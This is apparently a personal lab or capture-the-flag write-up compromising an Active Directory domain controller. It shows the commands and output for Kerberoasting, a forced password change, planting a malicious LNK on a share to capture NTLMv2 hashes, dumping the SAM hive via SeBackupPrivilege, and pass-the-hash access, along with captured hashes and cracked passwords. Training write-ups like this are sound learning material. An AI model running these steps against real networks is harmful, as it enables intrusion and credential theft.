# Attacktive Directory
- Platform:  HACKSMARTER
- Link: https://www.hacksmarter.org/courses/7ee340aa-68ab-47da-b529-1590a71df378/take/21---machine-overview
- OS: 
- Tags: AD

Disclaimer: This writeup is for my personal learning record only. Please kindly forgive any mistaken content. If there is any infringement, please contact me immediately and I will remove it.


DOMAIN=BUILDINGMAGIC.LOCAL
IP=10.1.219.178
USER=
PASS=

## Initial Data

```
id	username	full_name	role		password
1	r.widdleton	Ron Widdleton	Intern Builder	c4a21c4d438819d73d24851e7966229c
2	n.bottomsworth	Neville Bottomsworth Plannner	61ee643c5043eadbcdc6c9d1e3ebd298
3	l.layman	Luna Layman	Planner		8960516f904051176cc5ef67869de88f
4	c.smith		Chen Smith	Builder		bbd151e24516a48790b2cd5845e7f148
5	d.thomas	Dean Thomas	Builder		4d14ff3e264f6a9891aa6cea1cfa17cb
6	s.winnigan	Samuel Winnigan	HR Manager	078576a0569f4e0b758aedf650cb6d9a
7	p.jackson	Parvati Jackson	Shift Lead	eada74b2fa7f5e142ac412d767831b54
8	b.builder	Bob Builder	Electrician	dd4137bab3b52b55f99f18b7cd595448
9	t.ren		Theodore Ren	Safety Officer	bfaf794a81438488e57ee3954c27cd75
10	e.macmillan	Ernest Macmillan Surveyor	47d23284395f618bea1959e710bc68ef
```

### Online crack

![](assets/Pasted%20image%2020261229111321.png)
## Enumeration 

### Valid Credential

```
┌──(kali㉿kali)-[~/git/oscp-walkthroughs/AD/BuildingMagic]
└─$ nxc smb $IP  -u users.txt -p pass.txt          
SMB         10.1.219.178    445    DC01             [*] Windows Server 2022 Build 20348 x64 (name:DC01) (domain:BUILDINGMAGIC.LOCAL) (signing:True) (SMBv1:None) (Null Auth:True)                                                                                                                                     
SMB         10.1.219.178    445    DC01             [+] BUILDINGMAGIC.LOCAL\r.widdleton:lilronron 
SMB         10.1.219.178    445    DC01             [-] Neo4J does not seem to be available on bolt://127.0.0.1:7687.

```


DOMAIN=BUILDINGMAGIC.LOCAL
IP=10.1.219.178
USER=r.widdleton
PASS=lilronron


###  Through Bloodhound. There is an account is available for  kerbroasting 
![](assets/Pasted%20image%2020261229112629.png)

### kerbroasting

```
nxc ldap $IP -d $DOMAIN -u $USER -p $PASS --kerberoasting kerb.txt
LDAP        10.1.219.178    389    DC01             [*] Windows Server 2022 Build 20348 (name:DC01) (domain:BUILDINGMAGIC.LOCAL) (signing:None) (channel binding:No TLS cert)                                                                                                                                         
LDAP        10.1.219.178    389    DC01             [+] BUILDINGMAGIC.LOCAL\r.widdleton:lilronron 
LDAP        10.1.219.178    389    DC01             [-] Provided Neo4J credentials (neo4j:bloodhoundcommunityedition) are not valid.
LDAP        10.1.219.178    389    DC01             [*] Skipping disabled account: krbtgt
LDAP        10.1.219.178    389    DC01             [*] Total of records returned 1
LDAP        10.1.219.178    389    DC01             [*] sAMAccountName: r.haggard, memberOf: [], pwdLastSet: 2025-05-16 05:09:04.002067, lastLogon: 2025-05-16 06:34:51.644710
LDAP        10.1.219.178    389    DC01             $krb5tgs$23$*r.haggard$BUILDINGMAGIC.LOCAL$BUILDINGMAGIC.LOCAL\r.haggard*$98d3fdcc6159cb0f43489f96e6ce0b36$187fda26e488c3c7cd7eb054b46cc0741267ca63531c808a37f81bab52ffdb4cd42383acf768c0407224452e3b078bfa4c64524cfe310e3067763aba314b597ac006529677c338ac11e91da2e2e8bb4ac7d6abb822e1d7ef3ee71e2b2899679c8d09e4d2607d4126c2730faee764a2197a7a03ed8588b0456b0e7848d7c992eb5d931a56aea1c2cd9b4c228ba369d5e3c89efdc674a4529d1ca49f8434c33e0e2430089ad293e57d076b1ecbac20fa3542a52cb3516d262ca842fc600955d47ea0123078acc1f71477629ee63752cd72dc80f16a70cbfaeb64f32107b1a673061f1ba103ebc5ba5038e5aaa4c613fe2f98d4463eb9fb1879c5262b2daf47c708e592237a1107d361f12db978f9c2e539db0041c74d9cdb0672a8c5ca77a3146a09c7976e94feff49cff87bf4f0203fb2d8273d50536f1b9079b69e5debd31d1399f6c41e445ce98f3b93a4fa23e6552d3cd4dab4d1e389e175e9abd84268a984ad035c833235cb0821debd8cd513c8a95ee7690738f7167f2e00d99bea804ebbf92c114722fef1c2678309bc13834959ab9c18ebe380e882e6081dee4aed53033767bb43e2c3a6c26d4541c22967c122ac9652184eec3d4a5da72f4110bf22d7d5639102d3a37860ab9067a39ace4370134e93a06436b6b7275e472f9ad1883d405564f52c5032a2de3575442a69f5e31231ae44c10d3d3d8060b36b44ca67b4361f15d8b3d3b0c2d0889020095426b3323069964eb7a18692578d9f3a2516d743c09b086feb40545c0c21b3071374f79397efc4c5d6d3d702f7b6c546eecd6ede64f3102e325fd9a90ac7753b8ae3d6e69e12a1d4347407515aebcde64fa0678440dc983690cecf17a7d134dcf3f072882a2bfc2ec3717fdf7e36b870fb0fee1882c10ac9412737c070990c7f78ba374a21293112988841df4d9f8cf94876cc9c472a2a3ac26ae3cbe7bd2ec89b838c260e4b0993793939074018e9b6ba70381811f7f66b97240660a11d1338e952e70e179d99b44512975181d6ce6645304afb9c63ac4065a0b67a8a9687248b562a5dff60cb0e5fc460575f3e8f637cea89b72e88fa55561c7d254e764b6a2750c1442f1ef2133cc3c134dba6e544bfedc3da3c754a7685d829f043ed688dbe97f0209d3d66e2f5b7ed0e4ea8eff536ddae68c08567e503a83f40e0dfb2310510a0f3069b556b1c2b6abe984b4bc3f83ec687186d8757a0fa1dcd51b58d4c2d2b51734f98ebad267cdb684071970c63ab15978e76d2d6098c039e6ad0a7c29412ec6d4260029b23276ce0f0e1a5183a8c6a682d47e5626356bed242aedf22dd92d09aa63326203b4af53ab40bdd31a802479b632a8cf67b62a9def82329d832f4fdfca31eb63633ee55a8a8ae0505cb7ac2411348155f299505e6e1b82db6ce6c551626d7e52c4c45d4bcdc132799dfd1c51a3c74a34971feeeebf96b8b63e1e2d8ce280a88375d610a4437c9bba64d5b03f5eef20e3fc4cc8d45fb43294448fca8c72cdb525253a8170cb3ff7279c71e14c6e106bfb59cfa1e8a24280d625130

```

### Crack the Kerb Hash, and we get

```
r.haggard:rubeushagrid
```


DOMAIN=BUILDINGMAGIC.LOCAL
IP=10.1.219.178
USER=r.haggard
PASS=rubeushagrid

### ForceChangePassword

![](assets/Pasted%20image%2020261229114614.png)

```
==TUSER=h.potch== 
                                                                                                                                                           
┌──(kali㉿kali)-[~/git/oscp-walkthroughs/AD/BuildingMagic]
└─$ **nxc smb "$IP" -u "$USER" -p "$PASS" -M change-password -o USER="$TUSER"** NEWPASS=NewPass123!
/usr/lib/python3/dist-packages/lsassy/impacketfile.py:90: SyntaxWarning: 'return' in a 'finally' block
  return True
SMB         10.1.219.178    445    DC01             [*] Windows Server 2022 Build 20348 x64 (name:DC01) (domain:BUILDINGMAGIC.LOCAL) (signing:True) (SMBv1:None) (Null Auth:True)                                                                                                                                     
SMB         10.1.219.178    445    DC01             [+] BUILDINGMAGIC.LOCAL\r.haggard:rubeushagrid 
SMB         10.1.219.178    445    DC01             [-] Provided Neo4J credentials (neo4j:bloodhoundcommunityedition) are not valid.
CHANGE-P... 10.1.219.178    445    DC01             [+] Successfully changed password for h.potch


```

DOMAIN=BUILDINGMAGIC.LOCAL
IP=10.1.219.178
USER=h.potch
PASS=NewPass123!
KALI=10.200.148.210
SHARE=File-Share
## Initial Access 

### I did'nt find any  attack **vector** for now , And I looked back for the smb share files. And I found there was an writable share.

```
==smbmap -H $IP -u "$USER" -p "$PASS"==

    ________  ___      ___  _______   ___      ___       __         _______
   /"       )|"  \    /"  ||   _  "\ |"  \    /"  |     /""\       |   __ "\
  (:   \___/  \   \  //   |(. |_)  :) \   \  //   |    /    \      (. |__) :)
   \___  \    /\  \/.    ||:     \/   /\   \/.    |   /' /\  \     |:  ____/
    __/  \   |: \.        |(|  _  \  |: \.        |  //  __'  \    (|  /
   /" \   :) |.  \    /:  ||: |_)  :)|.  \    /:  | /   /  \   \  /|__/ \
  (_______/  |___|\__/|___|(_______/ |___|\__/|___|(___/    \___)(_______)
-----------------------------------------------------------------------------
SMBMap - Samba Share Enumerator v1.10.7 | Shawn Evans - ShawnDEvans@gmail.com
                     https://github.com/ShawnDEvans/smbmap

[*] Detected 1 hosts serving SMB                                                                                                  
[*] Established 1 SMB connections(s) and 1 authenticated session(s)                                                          
                                                                                                                                        
[+] IP: 10.1.219.178:445        Name: DC01.BUILDINGMAGIC.LOCAL  Status: Authenticated
        Disk                                                    Permissions     Comment
        ----                                                    -----------     -------
        ADMIN$                                                  NO ACCESS       Remote Admin
        C$                                                      NO ACCESS       Default share
        File-Share                                              READ, WRITE     Central Repository of Building Magic's files.
        IPC$                                                    READ ONLY       Remote IPC
        NETLOGON                                                READ ONLY       Logon server share 
        SYSVOL                                                  READ ONLY       Logon server share 
[*] Closed 1 connections                                                                             
```

### Responder Poison 

### Writing a link to SMB share

```
nxc smb $IP -u "$USER" -p "$PASS" -d $DOMAIN -M slinky -o SERVER=$KALI NAME=@Q4_report

/usr/lib/python3/dist-packages/lsassy/impacketfile.py:90: SyntaxWarning: 'return' in a 'finally' block
  return True
SMB         10.1.219.178    445    DC01             [*] Windows Server 2022 Build 20348 x64 (name:DC01) (domain:BUILDINGMAGIC.LOCAL) (signing:True) (SMBv1:None) (Null Auth:True)                                                                                                                                       
SMB         10.1.219.178    445    DC01             [+] BUILDINGMAGIC.LOCAL\h.potch:NewPass123! 
SMB         10.1.219.178    445    DC01             [-] Provided Neo4J credentials (neo4j:bloodhoundcommunityedition) are not valid.
SMB         10.1.219.178    445    DC01             [*] Enumerated shares
SMB         10.1.219.178    445    DC01             Share           Permissions     Remark
SMB         10.1.219.178    445    DC01             -----           -----------     ------
SMB         10.1.219.178    445    DC01             ADMIN$                          Remote Admin
SMB         10.1.219.178    445    DC01             C$                              Default share
SMB         10.1.219.178    445    DC01             File-Share      READ,WRITE      Central Repository of Building Magic's files.
SMB         10.1.219.178    445    DC01             IPC$            READ            Remote IPC
SMB         10.1.219.178    445    DC01             NETLOGON        READ            Logon server share 
SMB         10.1.219.178    445    DC01             SYSVOL          READ            Logon server share 
SLINKY      10.1.219.178    445    DC01             [+] Found writable share: File-Share
SLINKY      10.1.219.178    445    DC01             [+] Created LNK file on the File-Share share

```


**Sidenote:** I stuck here, because the responder never respond. After a few time, I tried again . The slinky doesn't work for me. But the ntlm_theft.py does work

```
smb: \> put onemore.lnk
putting file onemore.lnk as \onemore.lnk (2.1 kB/s) (average 2.1 kB/s)

```

#### What responder caught

```
[SMB] NTLMv2-SSP Hash     : h.grangon::BUILDINGMAGIC:e170e354682fdecc:E9FFC3981F84958201AFB80B4001391A:010100000000000000EBBE34CD97DD012BA34FCA0525521F0000000002000800580033005600410001001E00570049004E002D0031004900540035003800320037004C004A004E00430004003400570049004E002D0031004900540035003800320037004C004A004E0043002E0058003300560041002E004C004F00430041004C000300140058003300560041002E004C004F00430041004C000500140058003300560041002E004C004F00430041004C000700080000EBBE34CD97DD010600040002000000080030003000000000000000000000000040000020C3A82FB8F86777AC0B719D431B42DC6A9C6F61B8244C13EFB7AAD464C13B750A001000000000000000000000000000000000000900260063006900660073002F00310030002E003200300030002E003100340038002E003200310030000000000000000000
```

#### Cracked it

```
h.grangon:magic4ever
```

![](assets/Pasted%20image%2020261229200020.png)

note:  h.grangon has the remote **permission**


DOMAIN=BUILDINGMAGIC.LOCAL
IP=10.1.219.178
USER=h.grangon
PASS=magic4ever
## Post Exploitation 

#### SeBackupPrivilege 

```
*Evil-WinRM* PS C:\Users\h.grangon\desktop> whoami /priv

PRIVILEGES INFORMATION
----------------------

Privilege Name                Description                    State
============================= ============================== =======
SeMachineAccountPrivilege     Add workstations to domain     Enabled
SeBackupPrivilege             Back up files and directories  Enabled
SeChangeNotifyPrivilege       Bypass traverse checking       Enabled
SeIncreaseWorkingSetPrivilege Increase a process working set Enabled
*Evil-WinRM* PS C:\Users\h.grangon\desktop> 

```

## Privilege Escalation 

quick win
```
reg save hklm\sam sam                     
reg save hklm\system system              
impacket-secretsdump -sam sam -system system local
```

**Result:** The hashes for local users, including the `Administrator` account, are dumped. While the local administrator account is disabled, the hash itself can be used in a **password reuse** attack against other accounts in the domain.

From BloodHound, I knew the A.FLATCH is Admin. So I try to spray hash to it

![](assets/Pasted%20image%2020261229204533.png)

```
evil-winrm -i $IP -u A.FLATCH -H '520126a03f5d5a8d836f1c4f34ede7ce'
                                        
Evil-WinRM shell v3.9
                                        
Warning: Remote path completions is disabled due to ruby limitation: undefined method `quoting_detection_proc' for module Reline
                                        
Data: For more information, check Evil-WinRM GitHub: https://github.com/Hackplayers/evil-winrm#Remote-path-completion
                                        
Info: Establishing connection to remote endpoint
*Evil-WinRM* PS C:\Users\a.flatch\Documents> cd ..\desktop

```